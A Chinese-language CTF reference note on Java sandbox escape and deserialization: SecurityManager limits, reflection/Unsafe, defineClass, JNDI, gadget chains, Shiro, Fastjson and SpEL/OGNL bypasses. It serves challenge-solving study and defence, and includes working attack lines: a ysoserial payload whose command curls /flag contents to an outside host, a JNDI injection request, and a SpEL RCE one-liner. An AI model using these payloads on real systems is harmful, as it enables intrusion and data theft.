---
title: "CTF Misc - Java 沙箱与反序列化边界"
categories: ["misc"]
topics:
  - "SecurityManager 与 AccessController 的检查模型"
  - "反射/Unsafe/MethodHandles 越过访问控制"
  - "自定义 ClassLoader 与 defineClass 逃逸"
  - "JNDI/RMI 出网与版本收紧"
  - "反序列化 gadget 与 JEP 290 过滤器"
  - "ScriptEngine/Groovy/SpEL/OGNL 表达式沙箱"
signals:
  - "请求体或文件以 AC ED 00 05 开头，或 base64 以 rO0AB 开头"
  - "代码中出现 ObjectInputStream.readObject 且未设置 ObjectInputFilter"
  - "启动参数含 -Djava.security.manager 或 -Djava.security.policy"
  - "出现 InitialContext.lookup / ldap:// / rmi:// / JndiObjectFactory"
  - "出现 ScriptEngineManager、GroovyShell、SpelExpressionParser、Ognl"
  - "Cookie 含 rememberMe=，或 JSON 含 @type / @class"
load_when: "遇到 Java 沙箱题、反序列化入口、表达式引擎或需要判断 JDK 版本可利用面时加载"
---

# CTF Misc - Java 沙箱与反序列化边界

> **适用版本**：JDK 8u71-8u441、JDK 11/17/21/24（JEP 290/396/403/411/486）、Shiro 1.x、Fastjson 1.2.x、Jackson 2.x、CommonsCollections 3.1-4.0
> **最后更新**：2026-12-13
> **覆盖**：SecurityManager 检查模型与失效、反射与 Unsafe 越权、ClassLoader 逃逸、JNDI/RMI 出网边界、gadget 与序列化过滤器、表达式引擎沙箱
> **参考**：JEP 290/396/403/411/486、ObjectInputFilter API、ysoserial、marshalsec、Apache Shiro 文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

Java 题的胜负手在"边界在哪一层"：是进程内 `SecurityManager` 做权限检查，是自定义 ClassLoader 做类白名单，还是表达式引擎做关键字黑名单。三者绕过方式完全不同，先定性再动手。

- 看到字节流以 `AC ED 00 05` 开头 → Java 原生序列化流；这是最直接的入口，先看有没有 `ObjectInputFilter`。
- 看到 base64 以 `rO0AB` 开头 → 同上，只是被 base64 包了一层；请求体、Cookie、文件内容都可能出现。
- 看到 `ObjectInputStream` 且没有 `setObjectInputFilter`/`setSerialFilter` → 反序列化无过滤，直接上 gadget 链。
- 看到启动参数 `-Djava.security.manager` 或代码里 `System.setSecurityManager` → 进程内沙箱，重点看 policy 文件与 `doPrivileged` 调用点。
- 看到 `AccessController.doPrivileged` 包住了危险操作 → 特权边界在调用栈上，逃逸点通常是让攻击者代码进入同一 ProtectionDomain。
- 看到 `Class.forName` + 白名单字符串比较 → 黑名单式限制，可用数组类名 `[Ljava.lang.String;`、反射、或大小写/编码差异绕过字符串比较。
- 看到 `InitialContext().lookup(...)` 或 `ldap://`、`rmi://` → JNDI 出网；8u191 之后远程 codebase 默认关闭，要改用本地 factory gadget。
- 看到 `ScriptEngineManager`、`Nashorn`、`GroovyShell`、`SpelExpressionParser`、`Ognl` → 表达式层沙箱，先确认是黑名单还是 `SimpleEvaluationContext`。
- 看到 Cookie `rememberMe=` → Shiro；先试默认 AES key，再考虑 padding oracle 与 gadget。
- 看到 JSON 里 `@type`（Fastjson）或 `@class`（Jackson）→ 多态反序列化，看是否开了 autoType/DefaultTyping。
- 看到 `jdk.internal.misc.Unsafe`、`--add-opens`、`setAccessible` → 反射越权路线，JDK 版本直接决定可行性。
- 看到报错 `java.lang.SecurityException: Prohibited package name` 或 `access denied ("java.io.FilePermission" ...)` → 确认 SecurityManager 生效，记录被拒的权限名，它就是需要绕过的目标。

判据对应的下一步：

- 有反序列化入口且 JDK ≤ 8u70 → 直接试 CommonsCollections 1（依赖 `AnnotationInvocationHandler`），不要先花时间找别的链。
- JDK ≥ 8u71 且 commons-collections 在 classpath → 改试 CC6（`TiedMapEntry` + `HashSet`），它不依赖被修复的类。
- 出现 JNDI 且目标 JDK ≥ 8u191 → 放弃远程 codebase，转向 `BeanFactory` + `ELProcessor` 或 `javaSerializedData` 二次反序列化。
- 只有 `ScriptEngine` 可用 → 先测 `Java.type` 是否被 ClassFilter 拦，再用 `Class.forName` 反射绕。
- 只有 SecurityManager 且 policy 极简 → 找 `doPrivileged` 与自定义 `Permission` 实现，绕过点在"谁的域被信任"。
- 全部被拦且能加载自己的类 → 转向 `defineClass` 直接定义字节码，跳过源码级过滤。

按序补测，命中即止：

1. `java -version` / 响应头 / 报错栈确认 JDK 版本，8u191、8u121、17、24 是四个关键分界。
2. `jdeps -v app.jar` 或解包看 `BOOT-INF/lib`，列出 gadget 依赖（commons-collections、fastjson、shiro、xstream）。
3. 用 `serialver` 或 `xxd` 确认序列化流的类名与 serialVersionUID。
4. 提交一个只含 `aced0005` 的短流，看报错是 `StreamCorruptedException` 还是被过滤器拦截。
5. 试 `Class.forName("java.lang.Runtime")` 与 `Runtime.getRuntime()` 两种写法，判断黑名单粒度。
6. 抓 DNS/HTTP 回连确认出网能力，没有回连就只能走本地 gadget。

## 核心知识点

### SecurityManager 的检查模型

- `SecurityManager` 的每个 `checkXxx` 最终落到 `checkPermission(Permission)`，由 `AccessController` 做栈帧遍历。
- 栈遍历会检查调用链上每一帧的 `ProtectionDomain`，直到遇到 `doPrivileged` 边界为止；边界之内的帧不再被检查。
- 因此 `doPrivileged` 不是"提权"，而是"截断检查"——如果特权代码本身属于受信域，攻击者只要让代码在截断点之后执行即可。
- policy 文件按 `grant codeBase "file:/path/-" { permission java.io.FilePermission "/tmp/-", "read"; }` 授权，粒度是代码来源而非调用者。
- `-Djava.security.manager=allow` 在 JDK 17 用于允许设置，JDK 18 起默认拒绝，JDK 24 起永久禁用（JEP 486）。
- JDK 17 起 `SecurityManager` 被标记 deprecated for removal（JEP 411），但功能仍在；不要因为看到 deprecation 警告就认定沙箱无效。
- 常见误配：policy 里给了 `AllPermission`、把应用 jar 的 codeBase 写成 `file:/app/-` 而攻击者能写该目录、或干脆 `-Djava.security.policy==` 指向空文件。
- 另一个误配：`System.setSecurityManager` 在 `main` 里调用，但线程池线程在设置之前创建，`Thread` 的 `AccessControlContext` 被继承为无限制。
- 逃逸思路只有两类：找到被信任域的代码路径（`doPrivileged`、系统类库），或让检查根本没有发生（换线程、换类加载器、直接调 native）。

```java
// 典型误配：整个应用域拿到 AllPermission，doPrivileged 形同虚设
grant codeBase "file:/opt/app/-" {
    permission java.security.AllPermission;
};
```

### 反射、Unsafe 与 MethodHandles

- `Class.forName(name)` 只做加载，`getDeclaredMethod` + `setAccessible(true)` 才拿到调用权；两步都可能被 SecurityManager 的 `checkPermission(ReflectPermission("suppressAccessChecks"))` 拦截。
- `sun.misc.Unsafe.getUnsafe()` 会检查调用者类加载器，直接调必抛 `SecurityException`；标准绕法是反射读私有静态字段 `theUnsafe`。
- `Unsafe.allocateInstance(Class)` 绕过构造函数创建对象，反序列化 gadget 常用它跳过校验逻辑。
- `Unsafe.objectFieldOffset` + `putObject` 可以写任意字段，包括 `final` 字段，绕过所有 Java 层不变量。
- JDK 11 移除了 `Unsafe.defineClass`，JDK 17 移除了 `Unsafe.defineAnonymousClass`；老 payload 在新 JDK 上会直接 `NoSuchMethodError`。
- `MethodHandles.Lookup.IMPL_LOOKUP` 是拥有全部权限的 Lookup，反射取到它等于拿到任意私有成员访问权。
- JDK 16 起强封装（JEP 396）默认拒绝深度反射，JDK 17 起（JEP 403）不再有 `--illegal-access=permit` 的宽松档，必须显式 `--add-opens java.base/java.lang.invoke=ALL-UNNAMED`。
- `MethodHandles.privateLookupIn(target, lookup)` 是"合法"的越权入口，只要调用方有 `MODULE` 读权限且目标包对调用方 open。
- `ReflectionFactory.newConstructorForSerialization` 可以在不调用构造函数的情况下实例化，配合 `Unsafe` 是构造 gadget 的标准手法。

```java
Field f = Unsafe.class.getDeclaredField("theUnsafe");
f.setAccessible(true);
Unsafe u = (Unsafe) f.get(null);
Object o = u.allocateInstance(Target.class);   // 不执行构造函数
```

### 类加载器与 defineClass 逃逸

- `ClassLoader.defineClass(String, byte[], int, int)` 是 protected，子类可直接调用；拿到一个自定义 ClassLoader 实例就等于能定义任意字节码。
- 定义出的类默认属于该 loader 的 ProtectionDomain，权限取决于构造 loader 时传入的 `CodeSource` 与 `ProtectionDomain`。
- 若沙箱只做"源码关键字过滤"或"类名黑名单"，用 `defineClass` 加载预先编译好的 payload 直接跳过全部检查。
- `ClassLoader.getSystemClassLoader()` 的父链是 `AppClassLoader` → `PlatformClassLoader` → `BootstrapClassLoader`，越往上权限越大。
- `Thread.currentThread().getContextClassLoader()` 常被框架替换，攻击者可以通过它加载 classpath 上未暴露的 gadget 类。
- JDK 9+ 的模块系统给 `defineClass` 加了包归属检查：往 `java.*` 包里定义类会抛 `SecurityException: Prohibited package name`。
- 绕法是把 payload 放在自定义包名下，再通过反射调用目标 API，而不是伪装成 JDK 内部类。
- `URLClassLoader` 从远程加载 jar 需要 `checkConnect` 与 `checkRead` 权限，沙箱里通常被拒；但 `defineClass` 不需要网络。

```java
class EvilLoader extends ClassLoader {
    Class<?> def(byte[] b) { return defineClass(null, b, 0, b.length); }
}
new EvilLoader().def(payloadBytes).getMethod("run").invoke(null);
```

### JNDI 与 RMI 的出网边界

- `InitialContext.lookup("ldap://host/x")` 在解析引用时会按 `javaReferenceAddress` 或 `javaSerializedData` 处理，前者可触发远程 codebase 加载。
- 远程 codebase 的开关是 `com.sun.jndi.ldap.object.trustURLCodebase` 与 `com.sun.jndi.rmi.object.trustURLCodebase`，默认值随版本收紧。
- JDK 8u121 起 RMI 的 `trustURLCodebase` 默认 false；8u191 起 LDAP 同样默认 false；这两个版本是 JNDI 题的分水岭。
- 关闭远程加载后仍有两条路：本地 factory（`javax.naming.spi.ObjectFactory` 实现类）与 LDAP 条目里的 `javaSerializedData`（二次反序列化）。
- Tomcat 自带 `org.apache.naming.factory.BeanFactory`，配合 `forceString` 与 `javax.el.ELProcessor` 可执行 EL，属于"不出网"利用。
- RMI 侧 `UnicastRemoteObject` + 恶意 `RMIServer` 可做反连，JRMPClient 链依赖目标主动连接攻击者。
- JDK 8u121+ 的 RMI 还会检查 `java.rmi.server.useCodebaseOnly`，默认 true 时忽略远端 codebase。
- 出网判据：目标能解析你的域名（DNS 日志）比能建立 TCP 更宽松，先测 DNS 再测 HTTP。

| 版本 | 关键变化 | 对利用的影响 |
| --- | --- | --- |
| 8u71 | 修复 `AnnotationInvocationHandler` | CC1 链失效，改 CC6 |
| 8u121 | RMI `trustURLCodebase` 默认 false | 远程 codebase 加载失效 |
| 8u191 | LDAP `trustURLCodebase` 默认 false | 转本地 factory 或二次反序列化 |
| 9 | JEP 290 序列化过滤器 | 需绕过 filter 或找未被过滤的入口 |
| 11 | 移除 `Unsafe.defineClass` | 改用 `ClassLoader.defineClass` |
| 16 | JEP 396 默认强封装 | 反射 JDK 内部字段需 `--add-opens` |
| 17 | JEP 411 弃用 SM；JEP 403 完全强封装 | SM 仍可用但内部 API 需显式开放 |
| 18 | 默认禁止 `setSecurityManager` | 需 `-Djava.security.manager=allow` |
| 24 | JEP 486 永久禁用 SM | 沙箱只能靠进程/容器隔离 |

### 反序列化 gadget 与过滤器

- gadget 链的本质是"可序列化类 + 重写 `readObject` + 能触发反射调用"，长度取决于 classpath 上恰好存在哪些库。
- CommonsCollections 的核心是 `InvokerTransformer`（反射调用任意方法）与 `ChainedTransformer`（串联）；CC1 依赖 `TransformedMap`，CC6 依赖 `TiedMapEntry` + `HashSet`。
- CC5 用 `BadAttributeValueExpException` 的 `val` 字段触发 `toString`，不依赖 `AnnotationInvocationHandler`，在 8u71 之后仍可用。
- Shiro 的 `rememberMe` 用 AES-CBC 加密序列化流，默认 key 是公开的硬编码值；拿到 key 后与普通反序列化无异。
- Fastjson 的 `@type` 走 `autoType` 机制，1.2.25 起有黑名单、1.2.68 起有 `safeMode`；绕过历史集中在 `expectClass` 与缓存类探测。
- Jackson 的 `enableDefaultTyping` 会读 `@class`，配合 `JdbcRowSetImpl` 或 `TemplatesImpl` 触发；未开启多态时 `@class` 只是普通字段。
- JEP 290 过滤器可以按类名、包名、数组长度、引用深度限制，配置项是 `jdk.serialFilter` 系统属性或 `ObjectInputFilter.Config.setSerialFilter`。
- 过滤器语法用 `;` 分隔、`!` 表示拒绝、`**` 匹配任意包、`maxdepth=N` 限深；只写黑名单时可以用未列出的类绕过。
- 过滤器挂在 `ObjectInputStream.setObjectInputFilter` 上是"每次流"级别，挂在 `Config` 上是"整个 JVM"级别，后者更容易被忽略。

```bash
# JVM 级别过滤器：只允许业务包，拒绝一切数组超长
-Djdk.serialFilter="com.example.**;java.base/*;!*;maxarray=1000;maxdepth=20"
```

### 表达式引擎与脚本沙箱

- Nashorn 在 JDK 15 被移除（JEP 372），JDK 11 及更早才有 `jdk.nashorn`；新环境默认只有 GraalJS 或外部 Rhino。
- Nashorn 的 `Java.type("java.lang.Runtime")` 直接拿类对象，`ClassFilter` 是唯一的拦截点；用 `Java.type("java.lang.Class").forName("java.lang.Runtime")` 可绕字符串匹配。
- GraalJS 的 `Context.newBuilder().allowAllAccess(false)` 会禁用 `Java.type`，但 `Polyglot` 的 host 访问仍需单独关。
- Spring SpEL 的 `StandardEvaluationContext` 支持 `T(java.lang.Runtime).getRuntime().exec(...)`；`SimpleEvaluationContext` 不支持 `T()`，是唯一安全的选项。
- OGNL 的 `_memberAccess` 控制静态方法访问，`#context` 可改；Struts2 系列漏洞的根因就是 OGNL 表达式可控。
- Groovy 的 `SecureASTCustomizer` 曾被发现可绕过（通过 `@Grab`、`MethodPointer`、`Closure` 等语法糖），不要把它当安全边界。
- `ScriptEngineManager` 会通过 SPI 加载 classpath 上所有引擎，`getEngineByName("js")` 在 JDK 15+ 返回 null，判据是引擎名而不是异常。
- 表达式层的"沙箱"几乎都是关键字黑名单，判据是 `T(`、`getRuntime`、`exec`、`ProcessBuilder` 是否被拦；绕过方式是换成反射或 `ScriptEngine` 二次加载。

```java
// SpEL：StandardEvaluationContext 下的一行 RCE
ExpressionParser p = new SpelExpressionParser();
p.parseExpression("T(java.lang.Runtime).getRuntime().exec('id')")
 .getValue(new StandardEvaluationContext());
```

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/算法层（JEP 与序列化规范本身是否还成立）｜L2 实现/库层（JDK 8u191/17/21/24/25、Shiro、Fastjson、CommonsCollections 的具体版本行为）｜L3 工具/环境层（容器 base image、`--add-opens`、过滤器配置、模块系统）｜L4 题型/出题层（CTF 里还打不打 gadget 链）；四层里最先被一次 JDK 大版本升级整体带走的是 L3，最慢的是 L1 的序列化语义。
- **L1｜SecurityManager 的 `checkPermission` 栈遍历模型**：已失效。JDK 17 用 JEP 411 把它标记为 deprecated for removal，JDK 18 起 `System.setSecurityManager` 默认抛 `UnsupportedOperationException`（要 `-Djava.security.manager=allow` 才放行），JDK 24（2025-03）按 JEP 486 永久禁用；本文"栈帧遍历 + doPrivileged 截断"的分析只对 JDK 23 及更早的镜像成立，新题只能靠进程或容器隔离。
- **L2｜JNDI 远程 codebase**：仅历史题。`com.sun.jndi.rmi.object.trustURLCodebase` 自 8u121、`com.sun.jndi.ldap.object.trustURLCodebase` 自 8u191 起默认 false，2023 年之后的镜像基本是 JDK 17/21，远程加载 jar 这条路已经封死；题面仍写 `ldap://` 加外部 jar 时，先 `java -version` 确认是不是故意降到 8u181 的老环境。
- **L2｜CommonsCollections gadget 链**：条件可用。CC1 依赖 `AnnotationInvocationHandler`，8u71 起失效；CC6（`TiedMapEntry` 加 `HashSet`）与 CC5 在 JDK 21 上仍能打通，前提是 classpath 上真有 commons-collections 3.1/4.0 且没开 JVM 级 `jdk.serialFilter`；2023 年后新题更爱把链藏进应用自己的 `readObject`。
- **L2｜Shiro 的 `rememberMe` 默认密钥**：窗口收窄。1.2.4 及更早用硬编码默认 key（即公开的那串 Base64，对应 CVE-2016-4437，1.2.5 修复），之后的版本改为启动时生成随机密钥；所以"默认 key 直接打"只对 1.2.4 一类老版本成立，新题更多考 CBC 无 MAC 的 padding oracle，具体以 Shiro 的 RELEASE-NOTES 为准。
- **L2｜Fastjson 的 `@type` 与 autoType**：窗口收窄。1.2.25 起默认关闭 autoType 并加黑名单、1.2.68 引入 safeMode、1.2.83（2022-05）之后 1.x 只做安全修复；2023 年后新项目基本改用 Fastjson 2，autoType 要显式开 `JSONReader.Feature.SupportAutoType`，拿老 `@type` 直打之前必须按目标版本重新确认。
- **L2｜Nashorn 与表达式引擎沙箱**：已失效。Nashorn 随 JDK 15（JEP 372）移除，JDK 17/21/25 上 `getEngineByName("js")` 返回 null，本文的 `Java.type` 路线只在 JDK 11 及更早成立；替代是 GraalJS，但 `allowAllAccess(false)` 之后仍要单独关掉 Polyglot 的 host 访问，SpEL 侧则应换 `SimpleEvaluationContext`。
- **L3｜JDK 16/17 的强封装**：窗口收窄。JEP 396（16）默认拒绝深度反射、JEP 403（17）取消 `--illegal-access=permit` 的宽松档，`setAccessible` 打 `java.base` 内部必须显式 `--add-opens`；JDK 23 又用 JEP 471 把 `sun.misc.Unsafe` 的内存访问方法标记为待移除，本文的 `theUnsafe` 反射写法在 JDK 21 上仍可用、到 JDK 25 要盯弃用警告。
- **L3｜JDK 25（2025-09 LTS）的镜像基线**：条件可用。`--add-opens` 与 `--add-exports` 仍然生效，但 `Unsafe.defineClass`（JDK 11 移除）与 `Unsafe.defineAnonymousClass`（JDK 17 移除）会让老 payload 直接 `NoSuchMethodError`；构造 gadget 要改用 `MethodHandles.Lookup.IMPL_LOOKUP` 或 `ReflectionFactory`，本文的 `ClassLoader.defineClass` 那条逃逸路径反而更稳。
- **L4｜题型重心**：仍然成立。2023 年后 Java 题从"手搓 gadget 链"转向"给源码找 `ObjectInputFilter` 配置漏洞"和"表达式引擎黑名单绕过"，JDK 24 之后 SecurityManager 题基本绝迹；判据是入口给的是 `aced0005` 字节流还是 `@type`、`T(` 这类字符串。
- **验证**：先 `java -version` 与 `java --list-modules | grep -c jdk.scripting.nashorn` 定版本与引擎，再在 jshell 里执行 `System.setSecurityManager(new SecurityManager())`，JDK 18 起不加 `-Djava.security.manager=allow` 必抛 `UnsupportedOperationException`、JDK 24 起加了也抛，两步就能确认本文 SecurityManager 章是否还适用。

## 攻击链与解题流程

### Step 1 定性：入口与 JDK 版本

**目的**：确定攻击面是反序列化、表达式、还是进程内权限沙箱，并锁定 JDK 版本带来的能力边界。
**命令**：
```bash
xxd -l 8 body.bin            # 是否 ac ed 00 05
unzip -l app.jar | head -30  # 依赖与版本
jdeps -summary app.jar 2>/dev/null | head
curl -s http://target/actuator/env | grep -i java.version
```
**失败分支**：拿不到版本就靠行为探测——提交 `aced0005` 看是否被过滤器拦、提交 `T(` 看 SpEL 是否解析、提交 `Runtime` 看黑名单文案；三种回显足以区分沙箱类型。

### Step 2 定位过滤点

**目的**：找到"哪一行代码在拦我"，而不是盲目换 payload。
**命令**：
```bash
grep -rn "ObjectInputFilter\|setSerialFilter\|resolveClass" src/ 2>/dev/null
grep -rn "SecurityManager\|doPrivileged\|checkPermission" src/ 2>/dev/null
grep -rn "ClassFilter\|setClassFilter\|allowAllAccess" src/ 2>/dev/null
```
**失败分支**：源码不可得时用错误信息反推——`InvalidClassException` 说明类名被拒，`SecurityException` 说明权限被拒，`ScriptException` 说明表达式被拒；三者对应三条不同的绕过路线。

### Step 3 选择逃逸原语

**目的**：在"过滤器/安全管理器/类加载器"三层里选一个还没被堵死的口子。
**命令**：
```bash
# 反序列化：按依赖挑链
java -jar ysoserial.jar CommonsCollections6 'id' | base64 -w0
# 表达式：试反射绕黑名单
echo 'Class.forName("java.lang.Runtime").getMethod("exec",String.class)' > probe.txt
# 类加载：直接用 defineClass 定义预编译 payload
javac -d . Payload.java && jar cf p.jar Payload.class
```
**失败分支**：所有链都报 `ClassNotFoundException` 说明 classpath 太干净，改为找应用自身的 `readObject` 或 `toString` 触发点；若连入口都没有，回到 Step 1 重新定性。

### Step 4 构造利用与出网

**目的**：把原语变成可验证的效果——命令执行、文件读取或 DNS 回连，先证明"确实能出去"。
**命令**：
```bash
# JNDI 本地 factory 路线（不出网也能打）
java -jar JNDIExploit.jar -i 127.0.0.1 -l 1389 -p 8180
# 验证回连
sudo tcpdump -ni any port 53 or port 80
curl -s "http://target/api?x=\${jndi:ldap://your.host/a}"
```
**失败分支**：DNS 有回连但 TCP 不通，说明只放行了 UDP/53，改用 DNS 隧道取数据；完全无回连时改成盲打——用时间延迟（`sleep`）或错误差异作为侧信道。

### Step 5 落地与稳定化

**目的**：把一次性利用变成可重复、可读取结果的稳定通道，并完成 flag 提取。
**命令**：
```bash
java -jar ysoserial.jar CommonsCollections6 "bash -c 'curl http://your.host/$(cat /flag|base64 -w0)'" > p.ser
curl -s --data-binary @p.ser http://target/deser -o /dev/null
```
**失败分支**：命令被 `SecurityManager` 拦（`checkExec`）时改用纯 Java 文件读取（`Files.readAllBytes`）或 JNDI 取回；若连文件权限都没有，转为读环境变量与 `/proc/self/environ`。

## 常见变体与绕过

- **黑名单字符串比较**：机制是 `if (name.equals("java.lang.Runtime")) deny`；判据是换成 `Class.forName("java.lang.Run"+"time")` 后不再被拦。
- **过滤器只限类名**：机制是 `jdk.serialFilter` 只写 `!org.apache.commons.collections.**`；判据是换用未列入的等价链（如 `TiedMapEntry` 所在包）仍能触发。
- **自定义 resolveClass 白名单**：机制是重写 `resolveClass` 只放行业务类；判据是提交业务类名能过、gadget 类名报 `InvalidClassException`，此时走"业务类本身可被污染"的路线。
- **Shiro 默认 key**：机制是 `rememberMe` 用硬编码 AES key；判据是任意 payload 加密后服务端返回 500 而非 400，说明解密成功。
- **Fastjson safeMode 关闭**：机制是 `@type` 被缓存类探测绕过；判据是 `{"@type":"java.lang.Class","val":"..."}` 返回类信息而非报错。
- **SpEL SimpleEvaluationContext**：机制是禁用 `T()` 与 Bean 引用；判据是 `T(java.lang.Runtime)` 抛 `SpelEvaluationException`，此时改找 context 中被注册的自定义方法。
- **OGNL `_memberAccess` 收紧**：机制是把 `allowStaticMethodAccess` 置 false；判据是 `@java.lang.Runtime@getRuntime()` 报错，绕过方式是先改 `_memberAccess` 再调用。
- **JDK 17 强封装**：机制是 `setAccessible` 对 `java.base` 私有成员失败；判据是 `InaccessibleObjectException`，需要 `--add-opens` 或换不需要反射的原语。
- **SecurityManager 只拦 exec**：机制是 policy 里只撤销了 `FilePermission execute`；判据是 `Runtime.exec` 报错但 `Files.read` 正常，改走文件读取。
- **模块化应用**：机制是 JPMS 把 gadget 包放在未导出的模块里；判据是 `IllegalAccessError` 而非 `ClassNotFoundException`，需要用 `--add-exports` 或找已导出的入口。
- **容器只读文件系统**：机制是 `/` 只读但 `/tmp` 可写；判据是写文件报 `Read-only file system`，改为内存马或直接回显。

## 工具与脚本模板

- `ysoserial`：按链名生成 payload，`java -jar ysoserial.jar <chain> '<cmd>'`，先跑 `--help` 看当前版本支持哪些链。
- `ysoserial-all`：把依赖打全的版本，避免 `ClassNotFoundException` 干扰判断。
- `marshalsec`：起 LDAP/RMI 恶意服务，`java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer http://host/#Exploit 1389`。
- `JNDIExploit`：内置多种本地 factory gadget，适合 8u191 之后的场景。
- `serialver`：查类的 `serialVersionUID`，改序列化流时必备。
- `jdeps`：列出 jar 的模块与依赖，快速判断有没有 commons-collections/shiro/fastjson。
- `javap -c -p`：反编译字节码看 `readObject` 与 `checkPermission` 调用点。
- `CFR` / `Procyon`：高质量 Java 反编译器，读混淆过的沙箱实现。
- `jadx`：反编译 APK/Android 侧 Java 沙箱。
- `Burp Shiro 插件`：自动检测 `rememberMe` 默认 key 并生成 payload。
- `jcmd <pid> VM.system_properties`：运行时确认 `jdk.serialFilter` 与 `java.security.manager` 实际值。
- `tcpdump`/`dig`：验证 JNDI 出网与 DNS 回连，区分"被拦"与"没配好"。

最小验证脚本（起一个只允许业务类的过滤器，对照 payload 的类名）：

```java
import java.io.*;
import java.util.function.*;

public class FilterProbe {
    public static void main(String[] a) throws Exception {
        ObjectInputFilter f = ObjectInputFilter.Config.createFilter(
            "com.example.**;java.base/*;!*;maxdepth=10;maxarray=1000");
        try (ObjectInputStream in = new ObjectInputStream(new FileInputStream(a[0]))) {
            in.setObjectInputFilter(f);
            Object o = in.readObject();
            System.out.println("allowed: " + o.getClass().getName());
        } catch (InvalidClassException e) {
            System.out.println("rejected: " + e.getMessage());   // 类名被拒
        }
    }
}
```

序列化流快速体检（Python，标准库，读类名与长度）：

```python
import sys, struct

d = open(sys.argv[1], 'rb').read()
assert d[:4] == b'\xac\xed\x00\x05', 'not java serialization'
i, names = 4, []
while i < len(d) - 3:
    if d[i] == 0x73:                       # TC_OBJECT
        n = struct.unpack('>H', d[i+5:i+7])[0]
        names.append(d[i+7:i+7+n].decode('utf-8', 'replace'))
        i += 7 + n
    else:
        i += 1
print('\n'.join(names[:40]))
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `aced0005` 提交后无任何反应 | 入口不做反序列化，或流被 base64/gzip 二次包装 | 先确认 Content-Type 与解码顺序，再试原始二进制 |
| gadget 报 `ClassNotFoundException` | classpath 没有该链依赖，或类名被 resolveClass 白名单拦 | 换链或改用应用自身可序列化类，别硬凑依赖 |
| 8u191 上 LDAP 不回连 | 远程 codebase 默认关闭 | 改用本地 factory gadget 或 `javaSerializedData` |
| `SecurityException: access denied` | policy 未授权，`doPrivileged` 边界不在攻击者域内 | 记录被拒的权限名，换同类不同 API 或改走文件读 |
| `InaccessibleObjectException` | JDK 16+ 强封装 | 加 `--add-opens`，或改用不需要反射的原语 |
| SpEL 报 `SpelEvaluationException` | 用了 `SimpleEvaluationContext` | 转向 context 内已注册的方法或属性，别试 `T()` |
| Shiro payload 返回 400 | key 不是默认值，解密失败 | 先做 padding oracle 或从配置/源码里找 key |
| ysoserial 生成的流一提交就断连 | 过滤器在 `readObject` 前就抛异常，连接被重置 | 用较小的 payload 定位是长度限制还是类名限制 |

验证：

- 验证：payload 在本地同版本 JDK + 同依赖集合上能复现命令执行，才算链选对。
- 验证：过滤器前后同一 payload 分别返回 `allowed` 与 `rejected`，才算确认过滤器的实际生效点。
- 验证：DNS 回连日志里出现目标出口 IP，才算出网成立；仅有本地回显不算。
- 验证：命令执行的时间差与 `sleep 3` 的预期一致（误差 < 0.5 s），才算盲打侧信道可信。
- 验证：拿到的 flag 与目标文件内容逐字节一致，且读取路径不依赖你本地的类路径，才算结果可移植。

## 进阶方向

- 量化 JEP 290 过滤器在真实业务上的覆盖缺口：写一组只写黑名单的过滤器，统计有多少未被列出的类仍能组成链。
- 研究 JDK 21 虚拟线程下 `AccessController` 栈检查的行为变化，验证"换线程绕过"是否仍成立。
- 对 GraalJS 的 `allowAllAccess(false)` 做系统化攻击面梳理，重点是 host 对象与 `Polyglot` 的边界。
- 把 SpEL/OGNL 的黑名单绕法整理成语法层面的等价变换（字符串拼接、反射、`ScriptEngine` 二次加载），做成可自动生成的字典。
- 实测容器只读根文件系统下的落地方式（内存马、`/dev/shm`、`/tmp`），给出各方案的存活时间与检测特征。
- 研究 JDK 24 永久禁用 SecurityManager 之后，"进程内沙箱"还剩哪些可用手段（模块系统、`--enable-preview` 限制、容器 seccomp）。

## 参考来源

- [JEP 411: Deprecate the Security Manager for Removal](https://openjdk.org/jeps/411) — JDK 17 起 SM 的弃用状态与迁移建议（访问于 2026-12-13）
- [JEP 486: Permanently Disable the Security Manager](https://openjdk.org/jeps/486) — JDK 24 的最终处置（访问于 2026-12-13）
- [JEP 290: Filter Incoming Serialization Data](https://openjdk.org/jeps/290) — 序列化过滤器的设计动机与语义（访问于 2026-12-13）
- [JEP 396: Strongly Encapsulate JDK Internals by Default](https://openjdk.org/jeps/396) — 反射越权的版本分界（访问于 2026-12-13）
- [ObjectInputFilter API（Java SE 文档）](https://docs.oracle.com/en/java/javase/21/docs/api/java.base/java/io/ObjectInputFilter.html) — 过滤器语法与 `Config` 用法（访问于 2026-12-13）
- [SecurityManager API（Java SE 17 文档）](https://docs.oracle.com/en/java/javase/17/docs/api/java.base/java/lang/SecurityManager.html) — 各 `checkXxx` 与权限名的对应关系（访问于 2026-12-13）
- [ysoserial](https://github.com/frohoff/ysoserial) — gadget 链清单与依赖要求（访问于 2026-12-13）
- [marshalsec：JNDI/LDAP 利用服务](https://github.com/mbechler/marshalsec) — 起恶意 LDAP/RMI 服务的参考实现（访问于 2026-12-13）
- [Apache Shiro 官方文档](https://shiro.apache.org/) — `rememberMe` 的加密与配置项（访问于 2026-12-13）
